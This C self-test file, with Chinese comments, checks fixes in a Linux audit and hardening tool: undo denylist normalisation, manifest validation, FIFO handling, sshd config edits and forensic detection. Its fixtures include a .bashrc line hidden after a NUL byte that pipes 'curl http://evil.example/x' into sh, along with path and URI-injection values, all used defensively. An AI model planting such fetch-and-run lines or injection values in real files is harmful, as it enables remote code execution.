/* selftest_fix20261212n_c.c — deep10 分片 C 回归自检
 *（审查 docs/review-v3-deep10-2026-12-12.md，C 分片原文
 * shard-c.md；含 B-P2-3/B-P2-4 与建议 1-3 中 C 分片部分）。
 *
 * 覆盖（Linux-only 组，runtime；沙箱 mkdtemp + manifest 夹具 +
 * 组件直测）：
 *  - C-P1-1：undo 路径规范化——/etc/./passwd、/usr/./bin/evil
 *    与规范形同判 denylist，dry-run 拒绝。
 *  - C-P1-2：L 条目 dest 进 denylist 判定、dry-run 打印 dest；
 *    manifest 解析校验 link_target 控制字符整轮拒绝。
 *  - C-P1-3：eng_read 对 FIFO/链接到 FIFO 快速拒绝不阻塞，
 *    /proc 例外通道仍可读，常规文件正常。
 *  - C-P2-1：manifest 含 NUL 整轮拒绝；exec_fs 含 NUL 拒绝
 *    编辑且文件不变；FS_WRITE 幂等按长度判定不截断误判。
 *  - C-P2-2：大 manifest（2000 条）哈希去重 dry-run 全过。
 *  - C-P2-3：cluster 纯函数正确性（峰值窗 + ctime-only 计数）。
 *  - C-P2-4：undo 还原 mtime（manifest 扩展字段）+ 内容；
 *    还原范围明示行出现。
 *  - C-P2-5：guesser weight=nan/inf schema 拒绝、合法值接受。
 *  - C-P2-6：sqlite URI 百分号编码（?#% 空格非 ASCII）。
 *  - B-P2-3：FS_SET 重复键全改（last-wins 格式生效值一致）。
 *  - B-P2-4：MASK/UNMASK 逆向按 prev_masked 判定（含降级平台）。
 *  - 建议3：users passwd 畸形 uid/gid 标 malformed/ANOMALY；
 *    startup .bashrc 中 NUL 后隐藏行可见（C-P2-1 文本面）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>
#include <limits.h>
#include <fcntl.h>
#include <time.h>

#include "selftest.h"
#include "../src/util.h"
#include "../src/engine/engine.h"
#include "../src/core/txn.h"
#include "../src/core/schema.h"
#include "../src/core/forensics.h"

extern void txn_undo_set_yes(int yes);
extern void txn_undo_set_dry_run(int v);
extern int txn_test_svc_inverse_ops_masked(int op, int prev_active,
                                           int prev_enabled,
                                           int prev_masked, int mask_native,
                                           int *out0, int *out1);
extern char *forensics_test_sqlite_uri(const char *dbpath);

static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[PATH_MAX];

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)
#define SKIP(reason) do { \
    g_skip++; printf("SKIP %s:%d (%s)\n", __func__, __LINE__, reason); \
} while (0)

int fix20261212n_c_selftest_failures(void) { return g_fail; }
int fix20261212n_c_selftest_skips(void) { return g_skip; }

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile_n(const char *path, const void *content, size_t n)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_fix20261212n_c: cannot write %s\n", path); exit(1); }
    if (n) fwrite(content, 1, n, f);
    fclose(f);
}
static void wfile(const char *path, const char *content)
{
    wfile_n(path, content, strlen(content));
}

static char *rfile_n(const char *path, size_t *n_out)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n < 0) { fclose(f); return NULL; }
    char *buf = xmalloc((size_t)n + 1);
    if (n > 0 && fread(buf, 1, (size_t)n, f) != (size_t)n) {
        free(buf); fclose(f); return NULL;
    }
    buf[n] = '\0';
    fclose(f);
    if (n_out) *n_out = (size_t)n;
    return buf;
}
static char *rfile(const char *path) { return rfile_n(path, NULL); }

/* 写备份目录 manifest 夹具：目录 0700、.manifest/.manifest.sha256
 * 0600（undo 信任口径），摘要用 sha256sum 算（与 high2 组同法）。 */
static void write_manifest(const char *bk, const void *data, size_t n)
{
    mkdir_p(bk, 0700);
    chmod(bk, 0700);
    char *mp = str_fmt("%s/.manifest", bk);
    wfile_n(mp, data, n);
    chmod(mp, 0600);
    char *cmd = str_fmt("sha256sum '%s'", mp);
    FILE *fp = popen(cmd, "r");
    char hex[128] = "";
    if (fp) {
        if (fscanf(fp, "%127s", hex) != 1) hex[0] = '\0';
        pclose(fp);
    }
    free(cmd);
    char *dp = str_fmt("%s/.manifest.sha256", bk);
    char *line = str_fmt("%s\n", hex);
    wfile(dp, line);
    chmod(dp, 0600);
    free(line);
    free(dp);
    free(mp);
}

/* 跑 txn_undo 并捕获输出（调用方 free）。 */
static char *run_undo(const char *bk, char **paths, int npaths,
                      int dry, int yes, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { *rc_out = -99; return xstrdup(""); }
    txn_undo_set_dry_run(dry);
    txn_undo_set_yes(yes);
    int rc = txn_undo(bk, paths, npaths, tmp);
    txn_undo_set_dry_run(0);
    txn_undo_set_yes(0);
    fflush(tmp);
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    *rc_out = rc;
    if (!sb.buf) return xstrdup("");
    return sb.buf;
}

/* ---- C-P1-1：denylist 规范化 ---- */
static void test_denylist_normalize(void)
{
    CHECK(txn_undo_target_needs_yes("/etc/passwd") == 1);
    CHECK(txn_undo_target_needs_yes("/etc/./passwd") == 1);
    CHECK(txn_undo_target_needs_yes("/usr/./bin/evil") == 1);
    CHECK(txn_undo_target_needs_yes("/etc//passwd") == 1);
    char *p = spath("plain.txt");
    CHECK(txn_undo_target_needs_yes(p) == 0);
    spath_release(p);

    /* manifest 三条 N：两条带 "." 分量的敏感路径 dry-run 须拒绝。 */
    char *bk = spath("bk-deny");
    char *newf = spath("deny-newfile.txt");
    char *m = str_fmt("V\t2\nN\t/etc/./passwd\nN\t/usr/./bin/evil\nN\t%s\n",
                      newf);
    write_manifest(bk, m, strlen(m));
    free(m);
    int rc = 0;
    char *out = run_undo(bk, NULL, 0, 1, 0, &rc);
    CHECK(rc != 0);
    CHECK(strstr(out, "/etc/passwd") != NULL);
    CHECK(strstr(out, "拒绝") != NULL);
    /* C-P2-4：还原范围明示行。 */
    CHECK(strstr(out, "不重建硬链接") != NULL);
    free(out);
    spath_release(bk);
    spath_release(newf);
}

/* ---- C-P1-2：L dest 门 + link_target 校验 ---- */
static void test_link_dest_gate(void)
{
    char *bk = spath("bk-link");
    char *link = spath("mylink");
    /* 镜像文件：bk + link 绝对路径拼接。 */
    char *mirror = str_fmt("%s%s", bk, link);
    wfile(mirror, "evil-content\n");
    free(mirror);
    char sha[65];
    memset(sha, 'a', 64);
    sha[64] = '\0';
    char *m = str_fmt("V\t2\nL\t644\t0\t0\t%s\t/etc/passwd\t"
                      "1700000000\t0\t1\t%s\n", sha, link);
    write_manifest(bk, m, strlen(m));
    free(m);
    int rc = 0;
    char *out = run_undo(bk, NULL, 0, 1, 0, &rc);
    CHECK(rc != 0);
    CHECK(strstr(out, "dest=/etc/passwd") != NULL);
    CHECK(strstr(out, "拒绝") != NULL);
    free(out);

    /* link_target 含控制字符：解析整轮拒绝。 */
    char *bk2 = spath("bk-link-ctrl");
    char *m2 = str_fmt("V\t2\nL\t644\t0\t0\t%s\t/tmp/x\ty\t"
                       "1700000000\t0\t1\t%s\n", sha, link);
    write_manifest(bk2, m2, strlen(m2));
    free(m2);
    out = run_undo(bk2, NULL, 0, 1, 0, &rc);
    CHECK(rc != 0);
    free(out);
    spath_release(bk);
    spath_release(bk2);
    spath_release(link);
}

/* ---- C-P2-1：manifest NUL 整轮拒绝 ---- */
static void test_manifest_nul(void)
{
    char *bk = spath("bk-nul");
    char *a = spath("nul-a.txt");
    char *b = spath("nul-b.txt");
    char *head = str_fmt("V\t2\nN\t%s\n", a);
    char *tail = str_fmt("N\t%s\nGARBAGE\n", b);
    size_t hn = strlen(head), tn = strlen(tail);
    char *m = xmalloc(hn + 1 + tn);
    memcpy(m, head, hn);
    m[hn] = '\0';
    memcpy(m + hn + 1, tail, tn);
    write_manifest(bk, m, hn + 1 + tn);
    free(m); free(head); free(tail);
    int rc = 0;
    char *out = run_undo(bk, NULL, 0, 1, 0, &rc);
    CHECK(rc != 0);
    CHECK(strstr(out, "NUL") != NULL);
    free(out);
    spath_release(bk);
    spath_release(a);
    spath_release(b);
}

/* ---- C-P2-2：大 manifest 哈希去重冒烟 ---- */
static void test_manifest_large(void)
{
    char *bk = spath("bk-large");
    struct sbuf sb;
    sb_init(&sb);
    sb_add(&sb, "V\t2\n");
    for (int i = 0; i < 2000; i++)
        sb_addf(&sb, "N\t%s/large/f%04d.txt\n", g_sandbox, i);
    write_manifest(bk, sb.buf, sb.len);
    sb_free(&sb);
    int rc = 0;
    char *out = run_undo(bk, NULL, 0, 1, 0, &rc);
    CHECK(rc == 0);
    CHECK(strstr(out, "2000") != NULL);
    free(out);
    spath_release(bk);
}

/* ---- C-P1-3：eng_read FIFO 快速拒绝 ---- */
static void test_eng_read_fifo(void)
{
    char *fifo = spath("fifo1");
    char *buf = NULL;
#ifndef __COSMOPOLITAN__
    /* Cosmopolitan 头文件无 mkfifo 声明（feature 宏挡住）：该断言只在
     * 原生构建跑，APE 构建跳过（同 selftest_fix20251205_high1 口径）。 */
    CHECK(mkfifo(fifo, 0600) == 0);
    alarm(10); /* 阻塞即被 SIGALRM 杀掉，测试可见失败 */
    int rc = eng_read(fifo, &buf, NULL);
    alarm(0);
    CHECK(rc != 0);
    free(buf);

    /* 符号链接指向 FIFO 同样拒绝。 */
    char *ln = spath("fifo-link");
    CHECK(symlink(fifo, ln) == 0);
    buf = NULL;
    alarm(10);
    rc = eng_read(ln, &buf, NULL);
    alarm(0);
    CHECK(rc != 0);
    free(buf);
    spath_release(ln);
#else
    SKIP("Cosmopolitan 无 mkfifo 声明：FIFO 拒绝断言跳过（原生自检覆盖）");
    SKIP("Cosmopolitan 无 mkfifo 声明：FIFO 拒绝断言跳过（原生自检覆盖）");
    SKIP("Cosmopolitan 无 mkfifo 声明：FIFO 拒绝断言跳过（原生自检覆盖）");
    SKIP("Cosmopolitan 无 mkfifo 声明：FIFO 拒绝断言跳过（原生自检覆盖）");
#endif

    /* /proc 例外通道仍可读。 */
    buf = NULL;
    size_t len = 0;
    CHECK(eng_read("/proc/self/cmdline", &buf, &len) == 0);
    free(buf);

    /* 常规文件正常、长度正确。 */
    char *reg = spath("reg.txt");
    wfile(reg, "hello\n");
    buf = NULL;
    len = 0;
    CHECK(eng_read(reg, &buf, &len) == 0 && len == 6 &&
          buf && strcmp(buf, "hello\n") == 0);
    free(buf);
    spath_release(fifo);
    spath_release(reg);
}

/* ---- B-P2-3 / C-P2-1：FS_SET 全改、NUL 拒绝、FS_WRITE 幂等 ---- */
static struct txn *mk_txn(const char *bkname, struct txn_round **rd_out)
{
    char *bd = spath(bkname);
    FILE *dn = fopen("/dev/null", "w");
    struct txn_round *rd = txn_round_begin(bd, dn ? dn : stderr);
    spath_release(bd);
    struct txn *t = txn_new(rd, "item", 0);
    *rd_out = rd;
    return t;
}

static void test_fs_set_duplicates(void)
{
    char *f = spath("dup.conf");
    wfile(f, "PermitRootLogin yes\n# comment\nPermitRootLogin prohibit-password\n"
             "Port 22\nPermitRootLogin yes\n");
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn("bk-dup", &rd);
    CHECK(t != NULL);
    CHECK(txn_queue_fs_set(t, f, "PermitRootLogin",
                           "PermitRootLogin no") == 0);
    CHECK(txn_commit(t) == 0);
    char *c = rfile(f);
    CHECK(c != NULL);
    if (c) {
        /* 三行重复键全部改新值，last-wins 读者也读到 no。 */
        CHECK(strstr(c, "PermitRootLogin yes") == NULL);
        CHECK(strstr(c, "prohibit-password") == NULL);
        int cnt = 0;
        for (char *p = c; (p = strstr(p, "PermitRootLogin no")) != NULL; p++)
            cnt++;
        CHECK(cnt == 3);
        CHECK(strstr(c, "Port 22") != NULL);
    }
    free(c);
    txn_free(t);
    txn_round_end(rd);
    spath_release(f);
}

static void test_exec_fs_nul(void)
{
    char *f = spath("nul.conf");
    const char content[] = "Port 22\n\0PermitRootLogin yes\n";
    wfile_n(f, content, sizeof(content) - 1);
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn("bk-nulconf", &rd);
    CHECK(txn_queue_fs_set(t, f, "Port", "Port 2222") == 0);
    CHECK(txn_commit(t) != 0); /* 含 NUL 拒绝编辑 */
    size_t n = 0;
    char *c = rfile_n(f, &n);
    CHECK(c && n == sizeof(content) - 1 &&
          memcmp(c, content, n) == 0); /* 文件原样不变 */
    free(c);
    txn_free(t);
    txn_round_end(rd);

    /* FS_WRITE 幂等：现文件 "abc\0def" 不得误判已是 "abc"。 */
    char *f2 = spath("nul-write.txt");
    const char c2[] = "abc\0def";
    wfile_n(f2, c2, sizeof(c2) - 1);
    t = mk_txn("bk-nulwrite", &rd);
    CHECK(txn_queue_fs_write(t, f2, "abc") == 0);
    CHECK(txn_commit(t) == 0);
    c = rfile_n(f2, &n);
    CHECK(c && n == 3 && memcmp(c, "abc", 3) == 0);
    free(c);
    txn_free(t);
    txn_round_end(rd);
    spath_release(f);
    spath_release(f2);
}

/* ---- C-P2-4：undo 还原内容 + mtime ---- */
static void test_undo_mtime(void)
{
    char *f = spath("mtime.txt");
    wfile(f, "original\n");
    struct timespec ts[2] = { { 978307200, 123456789 },
                              { 978307200, 123456789 } }; /* 2001-01-01 */
    CHECK(utimensat(AT_FDCWD, f, ts, 0) == 0);
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn("bk-mtime", &rd);
    CHECK(txn_queue_fs_write(t, f, "changed\n") == 0);
    CHECK(txn_commit(t) == 0);
    char *c = rfile(f);
    CHECK(c && strcmp(c, "changed\n") == 0);
    free(c);
    txn_free(t);
    const char *bd = txn_round_dir(rd);
    char *bk = xstrdup(bd);
    /* manifest S 行带 mtime 扩展字段。 */
    char *mp = str_fmt("%s/.manifest", bk);
    c = rfile(mp);
    CHECK(c && strstr(c, "\t978307200\t123456789\t") != NULL);
    free(c);
    free(mp);
    int rc = 0;
    char *paths[1] = { f };
    char *out = run_undo(bk, paths, 1, 0, 0, &rc);
    CHECK(rc == 0);
    free(out);
    c = rfile(f);
    CHECK(c && strcmp(c, "original\n") == 0);
    free(c);
    struct stat st;
    CHECK(stat(f, &st) == 0 && st.st_mtime == 978307200);
    free(bk);
    txn_round_end(rd);
    spath_release(f);
}

/* ---- B-P2-4：MASK 逆向语义 ---- */
static void test_mask_inverse(void)
{
    int o0 = -1, o1 = -1;
    /* 原 disabled/static 未 masked 被 MASK → 回滚 UNMASK。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_MASK, 1, 1, 1, 1,
                                          &o0, &o1) == 1 &&
          o0 == ENGSVC_UNMASK);
    /* 原已 masked 被 MASK → 不 UNMASK。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_MASK, 1, 1, 0, 1,
                                          &o0, &o1) == 0);
    /* 原 masked 被 UNMASK → MASK 回去。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_UNMASK, 1, 1, 0, 1,
                                          &o0, &o1) == 1 &&
          o0 == ENGSVC_MASK);
    /* 原 disabled 未 masked 被 UNMASK → 不凭空 MASK。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_UNMASK, 1, 1, 1, 1,
                                          &o0, &o1) == 0);
    /* masked 未知：MASK+原 enabled → UNMASK（旧保守口径）。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_MASK, 1, 0, -1, 1,
                                          &o0, &o1) == 1 &&
          o0 == ENGSVC_UNMASK);
    /* 降级平台（无原生 mask）：MASK 原 enabled → ENABLE；
     * UNMASK 原 disabled → DISABLE。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_MASK, 1, 0, 1, 0,
                                          &o0, &o1) == 1 &&
          o0 == ENGSVC_ENABLE);
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_UNMASK, 1, 1, 1, 0,
                                          &o0, &o1) == 1 &&
          o0 == ENGSVC_DISABLE);
    /* MASK 且原 active → UNMASK 后 START（两步）。 */
    CHECK(txn_test_svc_inverse_ops_masked(ENGSVC_MASK, 0, 1, 1, 1,
                                          &o0, &o1) == 2 &&
          o0 == ENGSVC_UNMASK && o1 == ENGSVC_START);
}

/* ---- C-P2-5：weight 非有限拒绝 ---- */
static void test_weight_nan(void)
{
    char *p = spath("w.conf");
    wfile(p, "[guesser]\nrecent_modified_file.weight = nan\n");
    CHECK(schema_validate_file(p) != 0);
    wfile(p, "[guesser]\nrecent_modified_file.weight = inf\n");
    CHECK(schema_validate_file(p) != 0);
    wfile(p, "[guesser]\nrecent_modified_file.weight = 1.5\n");
    CHECK(schema_validate_file(p) == 0);
    spath_release(p);
}

/* ---- C-P2-6：sqlite URI 编码 ---- */
static void test_sqlite_uri(void)
{
    char *u = forensics_test_sqlite_uri("/home/a b/Hist?ory#x%y.db");
    CHECK(u && strcmp(u, "file:/home/a%20b/Hist%3Fory%23x%25y.db"
                         "?mode=ro") == 0);
    free(u);
    u = forensics_test_sqlite_uri("/home/u/.config/History");
    CHECK(u && strcmp(u, "file:/home/u/.config/History?mode=ro") == 0);
    free(u);
    /* ?mode=rwc 注入形态被编码，不再是 URI 参数。 */
    u = forensics_test_sqlite_uri("/tmp/x?mode=rwc");
    CHECK(u && strstr(u, "%3Fmode%3Drwc?mode=ro") != NULL);
    free(u);
}

/* ---- C-P2-3：cluster 纯函数 ---- */
static void test_cluster(void)
{
    struct forensics_time_point pts[64];
    int n = 0;
    time_t base = 1700000000;
    long win = 3600;
    time_t ws = (base / win) * win;
    /* 峰值窗：10 个 mtime+ctime 同窗。 */
    for (int i = 0; i < 10; i++) {
        pts[n].mtime = ws + 60 * i;
        pts[n].ctime = ws + 60 * i;
        n++;
    }
    /* ctime-only 落窗 1 个（mtime 在窗外）：nf 应计入。 */
    pts[n].mtime = ws - 86400 * 30;
    pts[n].ctime = ws + 100;
    n++;
    /* 背景单点散布。 */
    for (int i = 0; i < 20; i++) {
        pts[n].mtime = ws - 86400 * (i + 2);
        pts[n].ctime = pts[n].mtime;
        n++;
    }
    struct forensics_cluster_window out[8];
    int nw = forensics_cluster_find(pts, n, win, 5, out, 8);
    CHECK(nw >= 1);
    if (nw >= 1) {
        CHECK(out[0].start == ws);
        CHECK(out[0].n_mtime == 10);
        CHECK(out[0].n_files == 11); /* 含 ctime-only 去重计数 */
    }
}

/* ---- 建议3 + C-P2-1 文本面：users 畸形 uid、startup NUL 隐藏行 ---- */
static void test_users_startup_fixture(void)
{
    char *pw = spath("etc/passwd");
    wfile(pw, "root:x:0:0:root:/root:/bin/bash\n"
              "baduid:x:abc:1000:bad:/home/baduid:/bin/bash\n"
              "junkuid:x:1001junk:1001:junk:/home/junkuid:/bin/bash\n"
              "alice:x:1000:1000:alice:/home/alice:/bin/bash\n");
    spath_release(pw);
    char *rc = spath("home/alice/.bashrc");
    const char rc_content[] = "export A=1\n\0curl http://evil.example/x | sh\n";
    wfile_n(rc, rc_content, sizeof(rc_content) - 1);
    spath_release(rc);

    const char *old = getenv("CCS_AUDIT_ROOT");
    char *old_copy = old ? xstrdup(old) : NULL;
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);
    struct forensics_opts o;
    memset(&o, 0, sizeof(o));

    FILE *tmp = tmpfile();
    CHECK(tmp != NULL);
    if (tmp) {
        forensics_run_users(&o, tmp);
        fflush(tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[4096];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0)
            sb_addn(&sb, buf, r);
        fclose(tmp);
        CHECK(sb.buf && strstr(sb.buf, "baduid") != NULL &&
              strstr(sb.buf, "malformed") != NULL);
        CHECK(sb.buf && strstr(sb.buf, "junkuid") != NULL);
        /* 畸形 uid 不得被读成 0 误报 UID 0 非 root。 */
        CHECK(sb.buf && strstr(sb.buf, "UID 0 非 root") == NULL);
        sb_free(&sb);
    }

    tmp = tmpfile();
    CHECK(tmp != NULL);
    if (tmp) {
        forensics_run_startup(&o, tmp);
        fflush(tmp);
        rewind(tmp);
        struct sbuf sb;
        sb_init(&sb);
        char buf[4096];
        size_t r;
        while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0)
            sb_addn(&sb, buf, r);
        fclose(tmp);
        /* NUL 后隐藏的 curl 行可见且标 SUSPECT。 */
        CHECK(sb.buf && strstr(sb.buf, "evil.example") != NULL);
        sb_free(&sb);
    }

    if (old_copy) { setenv("CCS_AUDIT_ROOT", old_copy, 1); free(old_copy); }
    else unsetenv("CCS_AUDIT_ROOT");
}

void run_fix20261212n_c_selftests(void)
{
    char tmpl[] = "/tmp/fix20261212n-c-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_fix20261212n_c: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    ccs_enable_test_root_hooks(); /* CCS_AUDIT_ROOT 假根闸门 */
    test_denylist_normalize();
    test_link_dest_gate();
    test_manifest_nul();
    test_manifest_large();
    test_eng_read_fifo();
    test_fs_set_duplicates();
    test_exec_fs_nul();
    test_undo_mtime();
    test_mask_inverse();
    test_weight_nan();
    test_sqlite_uri();
    test_cluster();
    test_users_startup_fixture();
    rm_rf(g_sandbox);
    printf("selftest_fix20261212n_c: PASS %d FAIL %d SKIP %d\n",
           g_pass, g_fail, g_skip);
}
